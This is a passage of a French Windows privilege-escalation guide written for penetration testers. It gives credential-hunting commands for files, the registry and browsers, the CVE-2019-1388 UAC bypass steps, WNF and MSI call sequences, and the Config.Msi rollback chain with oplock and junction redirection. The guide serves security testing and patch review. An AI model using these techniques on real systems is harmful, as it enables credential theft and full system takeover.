Pour Firefox, [Mozilla indique](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) que les fichiers `key4.db` et `logins.json` d’un profil forment la paire constituée du fichier de clé et du fichier des identifiants chiffrés. Leur présence constitue seulement une piste : vérifiez si les deux fichiers sont lisibles, s’il existe des entrées enregistrées et si un mot de passe principal protège la clé avant de conclure que les identifiants sont utilisables. Si un identifiant récupéré appartient à un compte de domaine, examinez séparément les droits de contrôle effectifs des groupes de ce compte et les [droits de lecture ou de déchiffrement des mots de passe LAPS](../active-directory-methodology/laps.md) du groupe ; les artefacts du navigateur ne suffisent pas à établir une voie d’accès administrateur.

Outils d’extraction des mots de passe des navigateurs :

- Mimikatz : `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Écrasement de DLL COM**

**Le modèle d’objet composant (COM)** est une technologie intégrée au système d’exploitation Windows qui permet la **communication intercomposants** entre des composants logiciels écrits dans différents langages. Chaque composant COM est **identifié par un identifiant de classe (CLSID)** et expose des fonctionnalités via une ou plusieurs interfaces, identifiées par des identifiants d’interface (IID).

Les classes et interfaces COM sont définies dans le registre, respectivement sous **HKEY\CLASSES\ROOT\CLSID** et **HKEY\CLASSES\ROOT\Interface** . Ce registre est créé en fusionnant **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Dans les CLSID de ce registre, vous trouverez la sous-clé **InProcServer32** , qui contient une **valeur par défaut** pointant vers une **DLL** et une valeur appelée **ThreadingModel** , qui peut être **Apartment** (à thread unique), **Free** (à threads multiples), **Both** (à thread unique ou multiples) ou **Neutral** (indépendant des threads).

![Historique des navigateurs — Écrasement de DLL COM : Dans les CLSID de ce registre, vous trouverez la sous-clé InProcServer32, qui contient une valeur par défaut pointant vers une DLL et une valeur…](<../../images/image (729).png>)

En bref, si vous pouvez **écraser l’une des DLL** qui seront exécutées, vous pourriez **élever vos privilèges** si cette DLL est exécutée par un autre utilisateur.

Pour découvrir comment les attaquants utilisent le détournement COM comme mécanisme de persistance, consultez :


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Recherche générique de mots de passe dans les fichiers et le registre**

**Rechercher le contenu de fichiers**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Rechercher un fichier portant un nom précis**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Rechercher des noms de clés et des mots de passe dans le registre**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Outils de recherche de mots de passe

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **est un plugin msf** que j’ai créé pour **exécuter automatiquement chaque module POST de Metasploit qui recherche des identifiants** sur la victime.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) recherche automatiquement tous les fichiers contenant les mots de passe mentionnés sur cette page.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) est un autre excellent outil pour extraire les mots de passe d’un système.

L’outil [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) recherche les **sessions**, les **noms d’utilisateur** et les **mots de passe** de plusieurs outils qui enregistrent ces données en clair (PuTTY, WinSCP, FileZilla, SuperPuTTY et RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Gestionnaires divulgués

Imaginez qu’**un processus exécuté en tant que SYSTEM ouvre un nouveau processus** (`OpenProcess()`) avec un **accès complet**. Le même processus **crée également un nouveau processus** (`CreateProcess()`) **avec de faibles privilèges, mais en héritant de tous les handles ouverts du processus principal**.\
Ensuite, si vous avez un **accès complet au processus peu privilégié**, vous pouvez récupérer le **handle ouvert vers le processus privilégié créé** avec `OpenProcess()` et **injecter un shellcode**.\
[Lisez cet exemple pour en savoir plus sur **la détection et l’exploitation de cette vulnérabilité**.](leaked-handle-exploitation.md)\
[Lisez cet **autre article pour obtenir une explication plus complète sur la façon de tester et d’exploiter d’autres handles ouverts de processus et de threads hérités avec différents niveaux d’autorisation (pas uniquement un accès complet)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Usurpation d’identité d’un client de canal nommé

Les segments de mémoire partagée, appelés **canaux**, permettent la communication entre les processus et le transfert de données.

Windows fournit une fonctionnalité appelée **Named Pipes**, qui permet à des processus sans lien entre eux de partager des données, y compris sur différents réseaux. Cela ressemble à une architecture client/serveur, avec des rôles définis comme **serveur de canal nommé** et **client de canal nommé**.

Lorsqu’un **client** envoie des données via un canal, le **serveur** qui a configuré ce canal peut **adopter l’identité** du **client**, à condition de disposer des droits **SeImpersonate** nécessaires. Repérer un **processus privilégié** qui communique via un canal que vous pouvez imiter permet de **gagner des privilèges supérieurs** en adoptant l’identité de ce processus lorsqu’il interagit avec le canal que vous avez établi. Pour savoir comment exécuter une telle attaque, vous trouverez des guides utiles [**ici**](named-pipe-client-impersonation.md) et [**ici**](#from-high-integrity-to-system).

De plus, l’outil suivant permet d’**intercepter la communication d’un canal nommé avec un outil comme Burp :** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **et cet outil permet de répertorier et d’afficher tous les canaux afin de trouver des élévations de privilèges** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Écriture distante d’un DWORD par Telephony tapsrv menant à l’exécution de code à distance

Le service Telephony (TapiSrv), en mode serveur, expose `\\pipe\\tapsrv` (MS-TRP). Un client distant authentifié peut exploiter le chemin d’événements asynchrones basé sur les mailslots pour transformer `ClientAttach` en une **écriture de 4 octets** arbitraire dans tout fichier existant accessible en écriture par `NETWORK SERVICE`, puis obtenir des droits d’administrateur Telephony et charger une DLL arbitraire en tant que service. Déroulement complet :

- `ClientAttach` avec `pszDomainUser` défini sur un chemin existant accessible en écriture → le service l’ouvre via `CreateFileW(..., OPEN_EXISTING)` et l’utilise pour les écritures d’événements asynchrones.
- Chaque événement écrit le `InitContext` contrôlé par l’attaquant, provenant de `Initialize`, dans ce handle. Enregistrez une application de ligne avec `LRegisterRequestRecipient` (`Req_Func 61`), déclenchez `TRequestMakeCall` (`Req_Func 121`), récupérez les événements via `GetAsyncEvents` (`Req_Func 0`), puis désenregistrez/arrêtez le service pour répéter les écritures de manière déterministe.
- Ajoutez-vous à `[TapiAdministrators]` dans `C:\Windows\TAPI\tsec.ini`, reconnectez-vous, puis appelez `GetUIDllName` avec le chemin d’une DLL arbitraire pour exécuter `TSPI_providerUIIdentify` en tant que `NETWORK SERVICE`.

Plus de détails :

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Divers

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Extensions de fichiers pouvant exécuter des éléments sous Windows

Consultez la page **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Abus des gestionnaires de protocole et de ShellExecute via les moteurs de rendu Markdown

Les liens Markdown cliquables transmis à `ShellExecuteExW` peuvent déclencher des gestionnaires d’URI dangereux (`file:`, `ms-appinstaller:` ou tout schéma enregistré) et exécuter des fichiers contrôlés par un attaquant en tant qu’utilisateur actuel. Voir :

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Surveiller les lignes de commande à la recherche de mots de passe**

Lorsque vous obtenez un shell en tant qu’utilisateur, des tâches planifiées ou d’autres processus peuvent être exécutés et **transmettre des identifiants sur la ligne de commande**. Le script ci-dessous capture les lignes de commande des processus toutes les deux secondes et compare l’état actuel à l’état précédent, en affichant les différences.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Vol de mots de passe dans les processus

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>D’un utilisateur à faibles privilèges à NT\AUTHORITY SYSTEM (CVE-2019-1388) / contournement de l’UAC

Si vous avez accès à l’interface graphique (via la console ou RDP) et que l’UAC est activé, certaines versions de Microsoft Windows permettent d’exécuter un terminal ou tout autre processus, tel que « NT\AUTHORITY SYSTEM », à partir d’un compte utilisateur non privilégié.

Cela permet à la fois d’élever les privilèges et de contourner l’UAC au moyen de la même vulnérabilité. De plus, il n’est pas nécessaire d’installer quoi que ce soit et le binaire utilisé durant le processus est signé et publié par Microsoft.

Voici quelques-uns des systèmes concernés :

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Pour exploiter cette vulnérabilité, il faut effectuer les étapes suivantes :

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Tous les fichiers et renseignements nécessaires se trouvent dans le dépôt GitHub suivant :

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Du niveau moyen administrateur au niveau d’intégrité élevé / contournement de l’UAC

Consultez ceci pour **en savoir plus sur les niveaux d’intégrité** :


{{#ref}}
integrity-levels.md
{{#endref}}

Puis **consultez ceci pour en savoir plus sur l’UAC et ses contournements :**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Téléverser des jonctions de répertoire dans un répertoire racine servi

Une application peut créer un sous-répertoire de téléversement prévisible, y écrire un nom de fichier fourni par l’appelant, puis traiter le fichier. Si un utilisateur à faibles privilèges peut supprimer ce sous-répertoire et le remplacer par une jonction NTFS avant l’écriture côté serveur, l’écriture peut suivre la jonction jusqu’à un répertoire servi par le Web. Un script placé à cet endroit peut s’exécuter sous l’identité du service Web si le serveur exécute ce type de fichier. Il s’agit d’une possibilité d’écriture arbitraire propre à l’application ; un répertoire de téléversement accessible en écriture ou une jonction existante ne suffit pas à le démontrer.

Vérifiez la construction exacte du chemin et le moment de l’opération dans le gestionnaire de téléversement, les droits effectifs de suppression et de création de l’utilisateur sur le sous-répertoire, les ACL effectives de la destination, si le processus d’écriture suit les points d’analyse et si le serveur Web exécute les fichiers dans cette destination. Vérifiez séparément les identités des processus d’écriture et du serveur Web. Un inventaire passif peut révéler les ACL des répertoires et les métadonnées des points d’analyse, mais il ne permet pas d’établir le comportement du gestionnaire ni le remplacement futur par une jonction. Si l’exécution s’effectue sous un compte de service, inspectez le **jeton réel du processus** avant d’envisager une voie distincte d’exploitation des privilèges du jeton.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Nettoyage de tâches planifiées privilégiées déclenché par WNF

Une tâche planifiée qui interdit l’exécution manuelle peut néanmoins exposer un déclencheur accessible à un utilisateur non privilégié. Lors de l’audit d’une tâche privilégiée, exportez son XML et examinez **tous** les déclencheurs ainsi que la DACL de la tâche, le principal et l’action. En particulier, un `WnfStateChangeTrigger` désigne un état du Windows Notification Facility (WNF) ; si les autorisations de cet état permettent à l’utilisateur actuel de publier une mise à jour, l’utilisateur peut démarrer indirectement la tâche avec l’identité configurée, malgré `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Par exemple, la tâche Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` s’exécutait en tant que SYSTEM, acceptait les mises à jour de l’état WNF `7508BCA32C079E41` provenant d’un utilisateur standard, puis inspectait `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, même lorsque Recall était désactivé.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Pour tester l’accessibilité, résolvez `ZwUpdateWnfStateData` depuis `ntdll.dll`, soumettez une mise à jour vide pour le nom d’état de huit octets et corrélez le statut de retour avec les données de dernière exécution de la tâche ou l’activité Procmon. La sonde simplifiée suivante utilise la séquence d’octets de l’exemple de tâche Recall ; remplacez-la par les octets exportés pour la tâche testée.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Transformer un nettoyage récursif en suppression privilégiée

L’élément utile n’est pas le déclencheur à lui seul, mais une routine de nettoyage privilégiée qui accepte un répertoire contrôlé par l’attaquant. Suivez l’opération, de l’énumération à la modification finale : la découverte des profils/sessions, les enfants sélectionnés par caractères génériques, `SHCreateItemFromParsingName` et `IFileOperation::DeleteItem` indiquent fortement qu’un chemin précédemment vérifié sera ensuite parcouru de manière récursive. Si les descendants ne sont pas ouverts relativement à des handles de répertoire de confiance et validés avant la suppression, un attaquant peut modifier la résolution entre l’énumération et l’utilisation.<sup>[[43]](#references)</sup>

Associez le déclencheur WNF au [remplacement par oplock, jonction et lien symbolique de l’Object Manager](#from-folder-contents-delete-to-system-eop) décrit ci-dessous : l’oplock suspend le nettoyeur après qu’il a sélectionné l’enfant légitime, tandis que l’ancêtre accessible en écriture est remplacé, de sorte que la suppression privilégiée reprend et passe par `\RPC Control` pour atteindre la cible protégée. Dans la chaîne Recall, cela a permis la suppression par SYSTEM de `C:\Config.Msi`, nécessaire à la technique documentée de restauration MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Les descendants imbriqués contournent les correctifs superficiels pour les points d’analyse

La validation de la seule racine contrôlée par l’attaquant et de son enfant immédiat ne sécurise pas une suppression récursive fondée sur des chemins. Conservez ces objets vérifiés comme légitimes et déplacez le remplacement par jonction/oplock vers un enfant supplémentaire situé en dessous ; `IFileOperation::DeleteItem` finit par atteindre le descendant non validé et suit sa nouvelle cible. CVE-2026-20941 résulte précisément de cette catégorie de correctif incomplet : après le premier correctif Recall, `UKP` et le répertoire au format GUID étaient validés, mais l’ancienne opération de suppression récursive était conservée.<sup>[[43]](#references)</sup>

La méthode sûre consiste à ouvrir **chaque descendant** relativement à un handle de répertoire déjà fiable, à obtenir et vérifier le chemin/objet final résolu, puis à appliquer la disposition de suppression à ce handle vérifié. Ne validez pas un préfixe avant de revenir à une suppression récursive fondée sur des chemins. Lors de l’examen d’un correctif, inspectez également les structures au véritable point d’appel : dans ce cas, l’inspection à l’exécution de `OBJECT_ATTRIBUTES` dans `NtCreateFile` a montré un `RootDirectory` non nul et un nom relatif `{GUID}\\secure_file.lock`, réfutant la sortie trompeuse du décompilateur qui laissait penser qu’il existait une seconde primitive `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>De la suppression/déplacement/renommage arbitraire d’un dossier à l’élévation de privilèges SYSTEM

La technique décrite [**dans cet article de blog**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) avec un code d’exploitation [**disponible ici**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

L’attaque consiste essentiellement à exploiter la fonctionnalité de restauration de Windows Installer pour remplacer des fichiers légitimes par des fichiers malveillants pendant la désinstallation. Pour cela, l’attaquant doit créer un **programme d’installation MSI malveillant** qui sera utilisé pour détourner le dossier `C:\Config.Msi`, qui sera ensuite utilisé par Windows Installer pour stocker les fichiers de restauration lors de la désinstallation d’autres packages MSI ; ces fichiers de restauration auront été modifiés pour contenir la charge utile malveillante.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Injection du chemin de nettoyage COM de Windows Installer (CVE-2025-27727)

Un client disposant de privilèges faibles peut accéder au service `msiexec.exe` exécuté en tant que SYSTEM via l’objet COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). La rétro-ingénierie a identifié les appels `IMsiServer` concernés : `MsiBeginTransactionW` à l’offset `0xA0` de la vtable, `SetEEUIDirectoryAndFilter` à `0xC8` et `CleanupTempPackages` à `0x50`. Ces noms et offsets ont été obtenus par rétro-ingénierie et peuvent varier d’une version à l’autre.<sup>[[41]](#references)</sup>

Pour un utilisateur non administrateur, `SetEEUIDirectoryAndFilter` emprunte l’identité de l’appelant uniquement lors de l’ouverture du chemin fourni avec les options `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` et `FILE_FLAG_OPEN_REPARSE_POINT`. Cela prouve que l’appelant peut supprimer le répertoire et évite de suivre un point d’analyse, mais ne **lie pas** l’objet fichier vérifié au nettoyage ultérieur et ne prouve pas que Windows Installer l’a créé.<sup>[[41]](#references)</sup>

Après `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` programme le chemin comme dossier, quelle que soit la valeur du filtre fournie par l’appelant. Le service écrit une valeur `REG_DWORD` nommée sous `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages` : le nom de la valeur correspond au chemin contrôlé par l’appelant et les données `0x00000002` indiquent qu’il s’agit d’un dossier. `CleanupTempPackages(NULL, FALSE)` lance ensuite directement le nettoyage. Son processus de travail avec privilèges élevés énumère les valeurs du registre et transmet les entrées de dossier à `FDeleteFolder` pour une suppression récursive, sans vérifier la provenance du chemin. Si la suppression normale échoue, le code appelle également `LockdownPath`, efface les attributs du fichier et réessaie.<sup>[[41]](#references)</sup>

La séquence minimale d’appels reconstituée à partir de `msi.dll` est la suivante :<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

La primitive utile repose sur la réutilisation du chemin plutôt que sur une redirection par jonction. Enregistrez un `C:\Config.Msi` créé par l’attaquant, supprimez-le, puis laissez Windows Installer recréer ultérieurement le même chemin avec des données de restauration protégées. Le nettoyage fait confiance au nom obsolète `TempPackages` et supprime le nouveau répertoire en tant que SYSTEM. Cela contourne la protection prévue par `FILE_FLAG_OPEN_REPARSE_POINT` et la mesure d’atténuation de confiance dans les redirections, car aucun point d’analyse n’est nécessaire.<sup>[[41]](#references)</sup>

Cette primitive de suppression s’inscrit dans la chaîne de restauration ci-dessous : conservez l’entrée distincte `Installer\Folders`, supprimez le `C:\Config.Msi` protégé, recréez-le avec une DACL NULL et conservez un handle doté du droit `WRITE_DAC` avant que le programme d’installation ne renforce la DACL. Le handle ouvert au préalable peut rétablir une DACL permissive avec `NtSetSecurityObject` ; le fichier `.rbs` généré peut ensuite être remplacé avant la reprise de la restauration.<sup>[[41]](#references)</sup>

Microsoft a corrigé ce problème de chemin en empêchant `CMsiTransaction::SetEEUIDirectoryAndFilter` d’appeler `ScheduleFileOrFolderDelete` lorsque le nouvel indicateur de fonctionnalité est activé. L’appel COM peut toujours renvoyer un succès, mais le chemin contrôlé par l’attaquant n’est alors plus ajouté à `TempPackages`. Installez les mises à jour de sécurité Windows d’avril 2025 au lieu de considérer le retour réussi de la méthode comme un test de correctif.<sup>[[41]](#references)[[42]](#references)</sup>

La technique résumée est la suivante :

1. **Étape 1 – Préparation du détournement (laisser `C:\Config.Msi` vide)**

- Étape 1 : installer le MSI
    - Créez un fichier `.msi` qui installe un fichier inoffensif (p. ex. `dummy.txt`) dans un dossier accessible en écriture (`TARGETDIR`).
    - Définissez le programme d’installation comme étant **« conforme à l’UAC »**, afin qu’un **utilisateur non administrateur** puisse l’exécuter.
    - Gardez un **handle** ouvert sur le fichier après l’installation.

- Étape 2 : lancer la désinstallation
    - Désinstallez le même fichier `.msi`.
    - Le processus de désinstallation commence à déplacer les fichiers vers `C:\Config.Msi` et à les renommer en fichiers `.rbf` (sauvegardes de restauration).
    - **Interrogez le handle de fichier ouvert** à l’aide de `GetFinalPathNameByHandle` pour détecter quand le fichier devient `C:\Config.Msi\<random>.rbf`.

- Étape 3 : synchronisation personnalisée
    - Le fichier `.msi` inclut une **action personnalisée de désinstallation (`SyncOnRbfWritten`)** qui :
        - Signale quand le fichier `.rbf` a été écrit.
        - Puis **attend** un autre événement avant de poursuivre la désinstallation.

- Étape 4 : empêcher la suppression du fichier `.rbf`
    - À la réception du signal, **ouvrez le fichier `.rbf`** sans `FILE_SHARE_DELETE` — cela **empêche sa suppression**.
    - Puis **renvoyez le signal** pour que la désinstallation puisse se terminer.
    - Windows Installer ne parvient pas à supprimer le fichier `.rbf` et, comme il ne peut pas supprimer tout le contenu, **`C:\Config.Msi` n’est pas supprimé**.

- Étape 5 : supprimer manuellement le fichier `.rbf`
    - Vous (l’attaquant) supprimez manuellement le fichier `.rbf`.
    - Maintenant, **`C:\Config.Msi` est vide** et prêt à être détourné.

> À ce stade, **déclenchez la vulnérabilité permettant de supprimer arbitrairement un dossier au niveau SYSTEM** afin de supprimer `C:\Config.Msi`.

2. **Étape 2 – Remplacement des scripts de restauration par des scripts malveillants**

- Étape 6 : recréer `C:\Config.Msi` avec des ACL faibles
    - Recréez vous-même le dossier `C:\Config.Msi`.
    - Définissez des **ACL faibles** (par ex., Everyone:F) et **gardez un handle ouvert** avec `WRITE_DAC`.

- Étape 7 : lancer une autre installation
    - Réinstallez le fichier `.msi` avec :
        - `TARGETDIR` : emplacement accessible en écriture.
        - `ERROROUT` : variable qui déclenche un échec forcé.
    - Cette installation servira à déclencher à nouveau le **retour arrière** , qui lit les fichiers `.rbs` et `.rbf`.

- Étape 8 : surveiller les fichiers `.rbs`
    - Utilisez `ReadDirectoryChangesW` pour surveiller `C:\Config.Msi` jusqu’à l’apparition d’un nouveau fichier `.rbs`.
    - Relevez son nom de fichier.

- Étape 9 : synchroniser avant le retour arrière
    - Le fichier `.msi` contient une **action d’installation personnalisée (`SyncBeforeRollback`)** qui :
        - Signale un événement lorsque le fichier `.rbs` est créé.
        - Puis **attend** avant de continuer.

- Étape 10 : réappliquer des ACL faibles
    - Après avoir reçu l’événement `.rbs created` :
        - Windows Installer **réapplique des ACL strictes** à `C:\Config.Msi`.
        - Mais puisque vous avez toujours un handle avec `WRITE_DAC`, vous pouvez **réappliquer des ACL faibles** .

> Les ACL ne sont **appliquées qu’à l’ouverture du handle** ; vous pouvez donc toujours écrire dans le dossier.

- Étape 11 : déposer de faux fichiers `.rbs` et `.rbf`
    - Remplacez le fichier `.rbs` par un **faux script de retour arrière** qui indique à Windows de :
        - Restaurer votre fichier `.rbf` (DLL malveillante) dans un **emplacement privilégié** (par ex., `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Déposer votre faux fichier `.rbf` contenant une **charge utile DLL malveillante au niveau SYSTEM**.

- Étape 12 : déclencher le retour arrière
    - Signalez l’événement de synchronisation pour que le programme d’installation reprenne.
    - Une **action personnalisée de type 19 (`ErrorOut`)** est configurée pour **faire échouer intentionnellement l’installation** à un moment précis.
    - Cela déclenche **le début de la restauration**.

- Étape 13 : SYSTEM installe votre DLL
    - Windows Installer :
        - Lit votre fichier malveillant `.rbs`.
        - Copie votre DLL `.rbf` à l’emplacement cible.
    - Votre **DLL malveillante se trouve désormais dans un chemin chargé par SYSTEM**.

- Dernière étape : exécuter du code en tant que SYSTEM
    - Exécutez un **binaire approuvé à élévation automatique** (par exemple, `osk.exe`) qui charge la DLL dont vous avez détourné le chargement.
    - **Boum** : votre code est exécuté **en tant que SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>De la suppression, du déplacement ou du renommage arbitraire de fichiers à l’élévation de privilèges vers SYSTEM

La principale technique de restauration MSI (la précédente) suppose que vous pouvez supprimer un **dossier entier** (par exemple, `C:\Config.Msi`). Mais que faire si votre vulnérabilité permet uniquement la **suppression arbitraire de fichiers** ?

Vous pouvez exploiter les **mécanismes internes de NTFS** : chaque dossier possède un flux de données alternatif masqué appelé :

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Ce flux stocke les **métadonnées d’index** du dossier.

Ainsi, si vous **supprimez le flux `::$INDEX_ALLOCATION`** d’un dossier, NTFS **supprime le dossier entier** du système de fichiers.

Vous pouvez le faire à l’aide d’API standard de suppression de fichiers, telles que :
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Même si vous appelez une API de suppression de *fichier* , elle **supprime le dossier lui-même**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>De la suppression du contenu d’un dossier à l’élévation de privilèges vers SYSTEM
Et si votre primitive ne vous permet pas de supprimer des fichiers/dossiers arbitraires, mais qu’elle **permet bien de supprimer le contenu d’un dossier contrôlé par un attaquant** ?

1. Étape 1 : configurer un dossier et un fichier leurres
- Créer : `C:\temp\folder1`
- À l’intérieur : `C:\temp\folder1\file1.txt`

2. Étape 2 : placer un **oplock** sur `file1.txt`
- L’oplock **met l’exécution en pause** lorsqu’un processus privilégié tente de supprimer `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Étape 3 : Déclencher un processus SYSTEM (p. ex., `SilentCleanup`)
- Ce processus analyse des dossiers (p. ex., `%TEMP%`) et tente d’en supprimer le contenu.
- Lorsqu’il atteint `file1.txt`, le **verrouillage opportuniste (oplock) se déclenche** et transfère le contrôle à votre fonction de rappel.

4. Étape 4 : Dans la fonction de rappel de l’oplock – rediriger la suppression

- Option A : Déplacer `file1.txt` ailleurs
    - Cela vide `folder1` sans interrompre l’oplock.
    - Ne supprimez pas directement `file1.txt` — cela libérerait l’oplock prématurément.

- Option B : Convertir `folder1` en **jonction** :

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Option C : Créer un **lien symbolique** dans `\RPC Control` :
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Cela cible le flux interne NTFS qui stocke les métadonnées du dossier — le supprimer supprime le dossier.

5. Étape 5 : Libérer l’oplock
- Le processus SYSTEM continue et tente de supprimer `file1.txt`.
- Mais maintenant, à cause de la jonction et du lien symbolique, il supprime en réalité :
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Résultat** : `C:\Config.Msi` est supprimé par SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>De la création d’un dossier arbitraire au déni de service permanent

Exploiter une primitive qui permet de **créer un dossier arbitraire en tant que SYSTEM/admin** — même si **vous ne pouvez pas écrire de fichiers** ou **définir des autorisations faibles**.

Créer un **dossier** (et non un fichier) portant le nom d’un **pilote Windows critique**, p. ex. :
```
C:\Windows\System32\cng.sys
```

- Ce chemin correspond normalement au pilote en mode noyau `cng.sys`.
